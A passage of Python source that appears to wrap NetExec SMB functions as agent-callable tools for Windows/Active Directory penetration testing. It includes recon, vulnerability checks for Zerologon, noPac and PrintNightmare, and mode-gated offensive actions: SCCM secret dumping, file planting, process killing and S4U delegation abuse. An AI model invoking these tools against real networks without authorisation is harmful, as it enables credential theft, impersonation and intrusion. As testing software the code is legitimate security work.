            raise ValueError("pattern and regex are mutually exclusive; pass only one")
        auth = build_auth_flags(
            username=username, password=password, ntlm_hash=ntlm_hash, domain=domain,
            local_auth=local_auth, kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        flags = ["--spider", share]
        if folder:
            flags += ["--spider-folder", folder]
        if pattern:
            flags += ["--pattern", *pattern]
        if regex:
            flags += ["--regex", *regex]
        if content:
            flags.append("--content")
        if depth is not None:
            flags += ["--depth", str(depth)]
        outcome = await execute(get_config(), "smb", targets, auth + flags, offensive=False)
        return outcome.to_dict()

    @mcp.tool()
    async def smb_get_file(
        targets: list[str],
        share: str,
        remote_path: str,
        local_path: str | None = None,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Download a file from an SMB share (`--share <share> --get-file <remote> <local>`).

        `remote_path` is relative to `share`. `local_path` is OPTIONAL: a relative or omitted
        value lands under the downloads dir (NXC_DOWNLOADS_DIR, default <nxc_home>/downloads),
        defaulting to the remote basename; an absolute value is used verbatim. The result's
        `saved_to` is the absolute path where the file landed. LOOT-GATED (NXC_MODE=loot):
        read-only retrieval that harvests data from the target (no state change).
        """
        abs_path, was_rel, before = _resolve_download_path(get_config, local_path, remote_path)
        flags = ["--share", share, "--get-file", remote_path, abs_path]
        result = await _loot_run(
            get_config, flags, targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        return report_download(result, get_config(), abs_path, was_rel, before=before)

    @mcp.tool()
    async def smb_put_file(
        targets: list[str],
        share: str,
        local_path: str,
        remote_path: str,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Upload a file to an SMB share (`--share <share> --put-file <local> <remote>`).

        `local_path` is read from the nxc host and written to `remote_path` (relative
        to `share`) on the target. OFFENSIVE-GATED (NXC_MODE=full): writes/plants a
        file on the target.
        """
        flags = ["--share", share, "--put-file", local_path, remote_path]
        return await _offensive_run(
            get_config, flags, targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_get_folder(
        targets: list[str],
        share: str,
        remote_path: str,
        local_path: str | None = None,
        recursive: bool = True,
        ignore_empty_folders: bool = False,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Download a remote directory from an SMB share (`--share <share> --get-folder <remote> <local>`).

        `remote_path` is the directory on `share`; its contents are written under
        `local_path` on the nxc host. `recursive` (default true) walks subdirectories --
        set it false to add `--no-recursive`; `ignore_empty_folders` adds
        `--ignore-empty-folders` to skip empty directories. LOOT-GATED (NXC_MODE=loot):
        read-only retrieval that harvests data from the target (no state change).
        """
        abs_path, was_rel, before = _resolve_download_path(get_config, local_path, remote_path,
                                                           folder=True)
        flags = ["--share", share, "--get-folder", remote_path, abs_path]
        if not recursive:
            flags.append("--no-recursive")
        if ignore_empty_folders:
            flags.append("--ignore-empty-folders")
        result = await _loot_run(
            get_config, flags, targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        return report_download(result, get_config(), abs_path, was_rel, folder=True, before=before)

    # ---- Additional read-only enumeration ---- #

    @mcp.tool()
    async def smb_dir(
        targets: list[str],
        share: str = "C$",
        path: str | None = None,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """List the contents of a path on a share (`--share <share> --dir [path]`). Read-only.

        `path` is relative to `share` (default share C$, default path = share root).
        """
        flags = ["--share", share, "--dir"]
        if path is not None:
            flags.append(path)
        result = await _recon_run(
            get_config, flags, targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["entries"] = parse_dir(result["stdout"])
        return result

    @mcp.tool()
    async def smb_interfaces(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Enumerate the target's network interfaces (`--interfaces`). Read-only."""
        return await _recon_run(
            get_config, ["--interfaces"], targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_tasklist(
        targets: list[str],
        process_filter: str | None = None,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Enumerate running processes (`--tasklist`). Read-only.

        `process_filter` (optional) limits output to processes matching that name.
        """
        flags = ["--tasklist"]
        if process_filter is not None:
            flags.append(process_filter)
        return await _recon_run(
            get_config, flags, targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_wmi_query(
        targets: list[str],
        query: str,
        namespace: str | None = None,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Run a WMI query against the target (`--wmi-query <query>`). Read-only.

        `namespace` overrides the WMI namespace (default root\\cimv2).
        """
        if not query or not query.strip():
            raise ValueError("query is required for smb_wmi_query")
        flags = ["--wmi-query", query]
        if namespace:
            flags += ["--wmi-namespace", namespace]
        result = await _recon_run(
            get_config, flags, targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["rows"] = parse_wmi(result["stdout"])
        return result

    @mcp.tool()
    async def smb_gen_relay_list(
        targets: list[str],
        output_file: str,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Write hosts that don't require SMB signing to a file (`--gen-relay-list <file>`).

        Read-only recon: identifies NTLM-relay targets. `output_file` is written on
        the nxc host; a relative path lands under `<nxc_home>/output`, and the result gives
        the absolute path in `output_file`.
        """
        output_file = written_file(output_file, output_dir(), create=not get_config().dry_run)
        result = await _recon_run(
            get_config, ["--gen-relay-list", output_file], targets, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["output_file"] = output_file
        return result

    @mcp.tool()
    async def smb_generate_hosts_file(
        targets: list[str],
        output_file: str,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Build an /etc/hosts mapping (IP -> FQDN) from the targets (`--generate-hosts-file <file>`).

        Read-only recon. Useful when the testing host has **no DNS for the AD domain**:
        Kerberos/FQDN-based tools need name resolution. The result includes the parsed
        `hosts_entries` and `instructions` to apply them. In `suggest` mode it returns the
        command for you to run yourself; in `recon`/`full` it writes `output_file` on the
        nxc host (a relative path under `<nxc_home>/output`; `hosts_file` gives the absolute
        path). Applying it (review first!) typically: `sudo sh -c 'cat <file> >> /etc/hosts'`.
        """
        output_file = written_file(output_file, output_dir(), create=not get_config().dry_run)
        result = await _recon_run(
            get_config, ["--generate-hosts-file", output_file], targets, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["hosts_file"] = output_file
        if result["dry_run"]:
            result["instructions"] = (
                f"[suggest] Run the shown command to generate the hosts file, then review it "
                f"and append to /etc/hosts to enable FQDN/Kerberos resolution: "
                f"sudo sh -c 'cat {output_file} >> /etc/hosts'"
            )
        else:
            try:
                with open(os.path.expanduser(output_file), encoding="utf-8") as fh:
                    result["hosts_entries"] = parse_hosts_file(fh.read())
            except OSError:
                result["hosts_entries"] = []
            n = len(result["hosts_entries"])
            result["instructions"] = (
                f"Wrote {n} host entr{'y' if n == 1 else 'ies'} to {output_file} (on the nxc host). "
                f"Review it, then append to /etc/hosts to resolve these FQDNs without DNS: "
                f"sudo sh -c 'cat {output_file} >> /etc/hosts'"
            )
        return result

    @mcp.tool()
    async def smb_generate_krb5_file(
        targets: list[str],
        output_file: str,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Generate a `krb5.conf` for the target's realm (`--generate-krb5-file <file>`). Read-only.

        Companion to `smb_generate_hosts_file` for the Kerberos config side: when the
        testing host lacks a krb5 config, this writes one (realm, KDC, domain_realm) so
        `-k`/`--aesKey` auth works. The result includes the generated `krb5_conf` and
        `instructions`. Apply with: `export KRB5_CONFIG=<file>` (or copy to /etc/krb5.conf).
        In `suggest` mode it returns the command for you to run yourself. A relative
        `output_file` lands under `<nxc_home>/output`; `krb5_file` gives the absolute path.
        """
        output_file = written_file(output_file, output_dir(), create=not get_config().dry_run)
        result = await _recon_run(
            get_config, ["--generate-krb5-file", output_file], targets, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["krb5_file"] = output_file
        if result["dry_run"]:
            result["instructions"] = (
                f"[suggest] Run the shown command to generate the krb5.conf, then use it with: "
                f"export KRB5_CONFIG={output_file}"
            )
        else:
            try:
                with open(os.path.expanduser(output_file), encoding="utf-8") as fh:
                    result["krb5_conf"] = fh.read()
            except OSError:
                result["krb5_conf"] = ""
            result["instructions"] = (
                f"Wrote krb5.conf to {output_file} (on the nxc host). Use it for Kerberos auth "
                f"with: export KRB5_CONFIG={output_file}  (or copy it to /etc/krb5.conf)."
            )
        return result

    @mcp.tool()
    async def smb_generate_tgt(
        targets: list[str],
        output_file: str,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Request a Kerberos TGT and save it to a ccache file (`--generate-tgt <file>`).

        Authenticates with the supplied creds (password / `ntlm_hash` / `aes_key`) and
        writes a ccache to `output_file`. Then reuse it WITHOUT re-authenticating: pass
        `ccache="<output_file>"` to any tool here (it sets KRB5CCNAME for that call and
        adds `--use-kcache`), or `export KRB5CCNAME=<output_file>` in your own shell.
        A relative `output_file` lands under `<nxc_home>/output`; reuse the absolute path
        given in `ccache_file`. Read-only (it requests your own ticket).
        """
        output_file = written_file(ccache_name(output_file), output_dir(), create=not get_config().dry_run)
        result = await _recon_run(
            get_config, ["--generate-tgt", output_file], targets, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps,
            kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["ccache_file"] = output_file
        if result["dry_run"]:
            result["instructions"] = (
                f"[suggest] Run the shown command to write the TGT, then reuse it with "
                f"ccache=\"{output_file}\" on any tool (or export KRB5CCNAME={output_file})."
            )
        else:
            result["instructions"] = (
                f"TGT written to {output_file}. Reuse it without re-auth: pass "
                f"ccache=\"{output_file}\" to any tool here, or export KRB5CCNAME={output_file}."
            )
        return result

    @mcp.tool()
    async def smb_list_snapshots(
        targets: list[str],
        share: str | None = None,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """List VSS (Volume Shadow Copy) snapshots on the target (`--list-snapshots`). Requires admin.

        Read-only: useful as a precursor to snapshot-based credential dumping.
        `share` overrides the default (ADMIN$).
        """
        flags = ["--list-snapshots"]
        if share:
            flags.append(share)
        return await _recon_run(
            get_config, flags, targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    # ---- Additional offensive actions (offensive=True; NXC_MODE=full only) ---- #

    @mcp.tool()
    async def smb_sccm(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Dump SCCM secrets from the target (`--sccm`). Requires admin.

        OFFENSIVE-GATED (NXC_MODE=full): extracts credential material. Upstream
        turned `--sccm` into a plain flag (PR #1327, merged 2026-09-13): the old
        `disk`/`wmi` selector is gone and WMI-based SCCM dumping now lives on the
        `wmi` protocol.
        """
        flags = ["--sccm"]
        return await _offensive_run(
            get_config, flags, targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_taskkill(
        targets: list[str],
        process: str,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Kill a process on the target by PID or name (`--taskkill <pid|name>`). Requires admin.

        OFFENSIVE-GATED (NXC_MODE=full): terminates a process on the target.
        """
        if not process or not process.strip():
            raise ValueError("process (PID or name) is required for smb_taskkill")
        return await _offensive_run(
            get_config, ["--taskkill", process], targets, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_delegate(
        targets: list[str],
        impersonate_user: str,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
        self_only: bool = False,
        u2u: bool = False,
        spn: str | None = None,
        store_ticket: str | None = None,
    ) -> dict:
        """Abuse S4U delegation to impersonate a user (`--delegate <user>`). Requires delegation rights.

        Does S4U2Self + S4U2Proxy to obtain a service ticket as `impersonate_user`.
        `self_only=true` does only S4U2Self (`--self`); `u2u=true` uses User-to-User
        (`--u2u`); `spn` overrides the S4U2Proxy SPN (`--spn`); `store_ticket`
        saves the ticket to a file (`--generate-st`; a relative path lands under
        `<nxc_home>/output`, and `ticket_file` gives the absolute path).

        OFFENSIVE-GATED (NXC_MODE=full): credential/ticket abuse technique.
        """
        flags = ["--delegate", impersonate_user]
        if self_only:
            flags.append("--self")
        if u2u:
            flags.append("--u2u")
        if spn:
            flags += ["--spn", spn]
        if store_ticket:
            cfg = get_config()
            store_ticket = written_file(ccache_name(store_ticket), output_dir(),
                                        create=not cfg.dry_run and cfg.allow_offensive)
            flags += ["--generate-st", store_ticket]
        result = await _offensive_run(
            get_config, flags, targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        if store_ticket:
            result["ticket_file"] = store_ticket
        return result

    # ---- Promoted `-M` modules (first-class tools for high-value modules) ---- #
    # Detection/enum modules run in recon mode; credential-gathering ones are offensive.

    @mcp.tool()
    async def smb_zerologon(
        targets: list[str],
        username: str | None = None, password: str | None = None,
        ntlm_hash: str | None = None, domain: str | None = None, local_auth: bool = False,
        kerberos: bool = False, use_kcache: bool = False, cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Check if a DC is vulnerable to Zerologon / CVE-2020-1472 (`-M zerologon`). Read-only check.

        Detection only -- does NOT reset the machine account password.
        """
        return await _run_module(
            get_config, "zerologon", targets, offensive=False, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_nopac(
        targets: list[str],
        username: str | None = None, password: str | None = None,
        ntlm_hash: str | None = None, domain: str | None = None, local_auth: bool = False,
        kerberos: bool = False, use_kcache: bool = False, cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Check if a DC is vulnerable to noPac / CVE-2021-42278 & 42287 (`-M nopac`). Read-only check."""
        return await _run_module(
            get_config, "nopac", targets, offensive=False, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_printnightmare(
        targets: list[str],
        port: int | None = None,
        username: str | None = None, password: str | None = None,
        ntlm_hash: str | None = None, domain: str | None = None, local_auth: bool = False,
        kerberos: bool = False, use_kcache: bool = False, cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Check if a host is vulnerable to PrintNightmare (`-M printnightmare`). Read-only check.

        `port` overrides the RPC port (default 445).
        """
        return await _run_module(
            get_config, "printnightmare", targets, offensive=False,
            options={"PORT": port}, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_sccm_recon6(
        targets: list[str],
        username: str | None = None, password: str | None = None,
        ntlm_hash: str | None = None, domain: str | None = None, local_auth: bool = False,
        kerberos: bool = False, use_kcache: bool = False, cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Detect if the target is an SCCM Distribution Point / Primary Site Server (`-M sccm-recon6`). Read-only."""
        return await _run_module(
            get_config, "sccm-recon6", targets, offensive=False, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_ntlmv1(
        targets: list[str],
        username: str | None = None, password: str | None = None,
        ntlm_hash: str | None = None, domain: str | None = None, local_auth: bool = False,
        kerberos: bool = False, use_kcache: bool = False, cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Check whether NTLMv1 is allowed on the target (`-M ntlmv1`). Read-only. **Requires admin** (reads the registry)."""
        return await _run_module(
            get_config, "ntlmv1", targets, offensive=False, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_webdav(
        targets: list[str],
        message: str | None = None,
        username: str | None = None, password: str | None = None,
        ntlm_hash: str | None = None, domain: str | None = None, local_auth: bool = False,
        kerberos: bool = False, use_kcache: bool = False, cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Check whether the WebClient (WebDAV) service is running (`-M webdav`). Read-only.

        `message` overrides the info string (the module's `MSG` option; '{}' = target).
        """
        return await _run_module(
            get_config, "webdav", targets, offensive=False, options={"MSG": message},
            username=username, password=password, ntlm_hash=ntlm_hash, domain=domain,
            local_auth=local_auth, kerberos=kerberos, use_kcache=use_kcache,
            cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_spooler(
        targets: list[str],
        port: int | None = None,
        username: str | None = None, password: str | None = None,
        ntlm_hash: str | None = None, domain: str | None = None, local_auth: bool = False,
        kerberos: bool = False, use_kcache: bool = False, cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
